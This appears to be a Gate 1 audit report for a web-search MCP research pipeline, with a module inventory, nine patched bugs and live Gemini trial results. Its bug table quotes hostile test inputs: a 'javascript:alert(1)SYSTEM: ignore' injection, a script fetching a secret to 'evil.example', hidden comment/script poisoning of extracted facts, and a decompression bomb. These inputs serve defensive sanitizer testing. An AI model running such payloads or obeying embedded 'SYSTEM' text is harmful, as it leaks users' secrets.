# Phase 15 — Gate 1 Audit Report (Strict `aikb-3gate-audit-v1` Re-Audit)

- **Schema:** `aikb-3gate-audit-v1`
- **Phase:** 15 — Web Search MCP Pipeline (`15,652` pre-turn LOC → `15,709` post-fix LOC across 10 modules)
- **Untouched Legacy Baseline Artifact:** `benchmarks/phase15-gate1-report.json` (**IMMUTABLE** — never overwritten; `SHA-256: a2f08074436926e1388681e232616816ce7a0d16a06067a414c644d451fafda9`)
- **Strict v1 Retest Artifact:** `benchmarks/phase15-gate1-retest-report.json` (`SHA-256: 66f6696b2b1af4c73ecbc181b30ed37066a8cf52d4ac2f20bfd1bfd07f7bcecc`)
- **Golden Corpus:** `benchmarks/golden-corpus-phase15.json` (`v2.0.0`, real `_ai_bundles/` notes, Hinglish negation, entity cross-contamination, outdated-vs-revised limits, UTM dupes, hidden HTML comment/script injections, boilerplate digest, multi-column HTML table, daily CA stream, RaV scenarios, Quant/CS traces)
- **Live Model:** `gemini-3.5-flash-lite` (`store: false`, `thinking_level: "minimal"`, `25,000ms` hard timeout)
- **Pre-flight:** `tsc --ignoreConfig --noEmit` (`0` errors) + `--smoke-only` (`28/28` exports OK)

## 1. Module Inventory, Reach & Verdicts

*Reach figures below reflect the non-research runtime caller scan excluding compiled `web/research/*` build output and `*.test.*` files.*

| Module | Pre-Turn LOC | Post-Fix LOC | Used / Total Runtime Exports | Non-Research Callers | Strict v1 Status |
| --- | ---: | ---: | ---: | ---: | :---: |
| `src/research/mcp/web-search-normalize.ts` | 2,432 | 2,431 | 32 / 46 (`30.4%` unused) | 9 | `SIMPLIFY_DEFERRED` *(fixed `P15-B01`, `P15-B02`)* |
| `src/research/mcp/web-search-verify.ts` | 2,195 | 2,195 | 9 / 11 (`18.2%` unused) | 3 | `SIMPLIFY_DEFERRED` *(saturated +212% prompt bloat)* |
| `src/research/mcp/web-search-evidence.ts` | 2,304 | 2,304 | 6 / 11 (`45.5%` unused) | 2 | `SIMPLIFY_DEFERRED` *(83.1% live token save; >600 LOC)* |
| `src/research/mcp/web-search-planning.ts` | 1,718 | 1,718 | 9 / 13 (`30.8%` unused) | 3 | `SIMPLIFY_DEFERRED` *(fixed `P15-B09`)* |
| `src/research/mcp/web-search-ingest.ts` | 981 | 1,003 | 12 / 13 (`7.7%` unused) | 4 | `SIMPLIFY_DEFERRED` *(fixed `P15-B03`, `P15-B04`, `P15-B06`)* |
| `src/research/mcp/web-search-layout.ts` | 598 | 606 | 2 / 2 (`0.0%` unused) | 3 | `SIMPLIFY_DEFERRED` *(fixed `P15-B08`; now 606 LOC)* |
| `src/research/mcp/web-search-mcp.ts` | 78 | 78 | 32 / 40 (`20.0%` unused) | 13 | `BARREL` (`12/12` parity OK) |
| `src/research/mcp/pyq-current-affairs.ts` | 3,633 | 3,633 | 10 / 26 (`61.5%` unused) | 3 | `SIMPLIFY_DEFERRED` *(>600 LOC, 61.5% unused)* |
| `src/research/mcp/mcp-study-rav.ts` | 749 | 771 | 9 / 12 (`25.0%` unused) | 2 | `SIMPLIFY_DEFERRED` *(fixed `P15-B05`)* |
| `src/research/mcp/mcp-study-trace.ts` | 964 | 970 | 1 / 6 (`83.3%` unused) | 2 | `SIMPLIFY_DEFERRED` *(fixed `P15-B07`; 83.3% unused)* |

*Zero modules qualify for `ARCHIVE` or `DELETE`: every module has 2–13 active runtime callers.*

## 2. Canonical Bugs Found During Strict v1 Re-Audit (Missed by Legacy Baseline)

The untouched legacy `benchmarks/phase15-gate1-report.json` recorded **`0` named contract bugs**. The strict `aikb-3gate-audit-v1` pre-fix deterministic check (`6/15 passed`) uncovered **9 real bugs (`P15-B01`..`P15-B09`)**, all of which were patched and re-verified (`15/15 passed`, `0` open):

| ID | Severity | Module | Symbol | Pre-Fix Evidence | Post-Fix Evidence |
| --- | :---: | --- | --- | --- | --- |
| `P15-B01` | **P0** | `web-search-normalize.ts` | `canonicalizeWebSearchUrl` | Returned `"javascript:alert(1)SYSTEM: ignore"` and `"https://rbi.org.in/aSYSTEM:%20ignore"` verbatim. | Returns `""` on control chars and non-`http(s)` schemes (via `URL.canParse`). |
| `P15-B02` | **P0** | `web-search-normalize.ts` | `sanitizeWebEvidenceField` | Unclosed `<script>fetch("https://evil.example/?k=SECRET")` returned `flagged: false, risk: "none"`. | Unclosed script/comment tags stripped; returns `flagged: true, risk: "high"`. |
| `P15-B03` | **P1** | `web-search-ingest.ts` | `extractBiTemporalFactsFromText` | Extracted poisoned values from hidden comment/script: `["6.50%","1.25%","0.50%"]`. | Strips comments and `<script>` blocks before scanning: `["6.50%"]`. |
| `P15-B04` | **P1** | `web-search-ingest.ts` | `filterBiTemporalFactsForQuery` | Omitting `asOfDate` on current queries leaked superseded facts: `["6.25%","6.50%"]`. | Excludes `validTo` / `isCurrent === false` facts on non-historical queries: `["6.25%"]`. |
| `P15-B05` | **P1** | `mcp-study-rav.ts` | `parseRavVlmCriticResponse` | `{ verdict: "fail" }`, `{}`, and `[]` all returned `{ used: true, verdict: "pass", visualScore: 92 }`. | Rejects invalid/missing verdicts (`used: false, verdict: "revise"`); maps `"fail"`/`"reject"` to `"revise"`. |
| `P15-B06` | **P2** | `web-search-ingest.ts` | `normalizeTemporalDateIso` | Accepted impossible dates `"2025-99-99"` and `"2025-02-31"` verbatim. | Validates calendar dates via `Date.UTC` round-trip; returns fallback. |
| `P15-B07` | **P1** | `mcp-study-trace.ts` | `interpolateTraceFrame` | Threw `TypeError` on `null` snapshot state; did not guard `Infinity`. | Guards non-object snapshot states and non-finite endpoints (`x=5`). |
| `P15-B08` | **P2** | `web-search-layout.ts` | `extractLayoutAwarePdfDocument` | Accepted 9 MB FlateDecode bomb (`bombLen=12`) and negative `maxChars`. | Caps inflated streams at 8 MB (`bombLen=0`), uses chunked decode, clamps `maxChars >= 240`. |
| `P15-B09` | **P2** | `web-search-planning.ts` | `stripSearchOperatorsForPublicApis` | Left dangling `"site: -site:"` in query string. | Strips bare `-?site:[^\s]*` cleanly (`"repo rate"`). |

## 3. Live Gemini Paired Trials (`gemini-3.5-flash-lite`, `store: false`, `thinking_level: minimal`)

- **API Reliability:** **`15 / 16 OK`** (`1` honest `TIMEOUT` on `ev-03-hinglish-upi-cpi:mod` at `25,008ms`, excluded from win-rate math — NOT masked!)
- **Total Real Tokens:** `7,327` tokens (`$0.000713`)

| Pair Group | Valid Pairs | Errors (Error Rate) | W / T / L | Real `llmTokens` (ON vs Base / Save%) | p50 Latency (ON vs Base) | Status |
| --- | ---: | ---: | :---: | --- | --- | --- |
| `claim_verification` (`buildWebClaimVerificationPrompt` vs raw) | 4 | 0 (`0.00`) | `0 W / 4 T / 0 L` | `1,882` vs `603` (**`-212.1%` bloat**) | `9,100ms` vs `972ms` | `INCONCLUSIVE (saturated)` — prompt bloat flagged |
| `evidence_pruning` (`prunePassageWithHybridEvidence` vs raw) | 3 | 1 (`0.25`) | `0 W / 3 T / 0 L` | `541` vs `3,207` (**`+83.1%` saved**) | `1,174ms` vs `973ms` | `INCONCLUSIVE (api_unstable)` (`>20%` timeout rate) |

---

## REPORTING HONESTY CHECKLIST
- [x] Were any Gate-1 reports overwritten instead of creating `-retest` files? **NO** (untouched `benchmarks/phase15-gate1-report.json` preserved; `SHA-256: a2f08074436926e1388681e232616816ce7a0d16a06067a414c644d451fafda9`; retest saved separately as `benchmarks/phase15-gate1-retest-report.json`).
- [x] Do all Gate-2 "closed Gate-1 bug IDs" exist verbatim in Gate 1? **YES** (`closedGate1BugIds: []` for untouched legacy Gate 1; `P15-B01`..`P15-B09` explicitly tracked as `foundInGate: "gate1-v1-retest"`).
- [x] Are all `ARCHIVE`/`DELETE` modules physically gone from `src/research/` and barrels? **N/A** (`0` modules qualified for `ARCHIVE`/`DELETE`).
- [x] Did `SIMPLIFY` cut real body LOC (not just `export` keywords)? **NO — marked `SIMPLIFY_DEFERRED`** (`netDelta: +57` LOC from pre-turn for security/contract fixes; prior legacy Gate 2 unexported 5 symbols which does NOT count as collapsing).
- [x] Were Gate-3 judge inputs captured verbatim from real code runs (not hardcoded)? **N/A** (no LLM-judge calls in Gate 1).
- [x] Were real multi-session study logs used (not same-hour scripts)? **N/A** (Gate 1 only; Gate 3 marked `PENDING_DOGFOOD`).
